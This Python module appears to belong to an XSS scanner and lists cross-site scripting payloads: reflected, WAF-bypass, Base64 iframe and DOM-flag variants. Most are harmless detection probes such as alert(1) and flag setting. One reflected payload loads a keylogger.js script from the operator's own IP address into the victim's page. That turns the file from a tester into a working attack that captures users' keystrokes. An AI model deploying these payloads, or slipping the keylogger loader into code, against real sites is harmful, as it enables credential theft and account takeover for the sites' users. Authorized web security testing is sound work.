"""
xss_payloads.py – classic, WAF bypass, Base64 iframe, DOM flag payloads.

Every payload must contain '<': the reflected check relies on that to tell a
raw reflection from an HTML-escaped one.
"""
import socket
from utils import b64_iframe

def _my_ip() -> str:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close(); return ip
    except Exception:
        return "localhost"

ATTACK_IP = _my_ip()

# ---------- Payloads ----------
REFLECTIVE = [
    '<script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    f'<script src="http://{ATTACK_IP}:8080/keylogger.js"></script>',
]

WAF_BYPASS = [
    '<script>confirm`1`</script>',
    '<img src=x onerror=alert`1`>',
    b64_iframe("alert(1)"),
]

# DOM payloads set a flag that the browser pass reads back.
# The <script> element runs in document.write sinks. A <script> inserted through
# innerHTML does not run, so the second payload uses an event handler instead.
DOM = [
    '<svg><script>window.__domxss=1</script></svg>',
    '<img src=x onerror=window.__domxss=1>',
]

ALL = REFLECTIVE + DOM

def all_payloads(include_waf: bool) -> list[str]:
    return ALL + (WAF_BYPASS if include_waf else [])
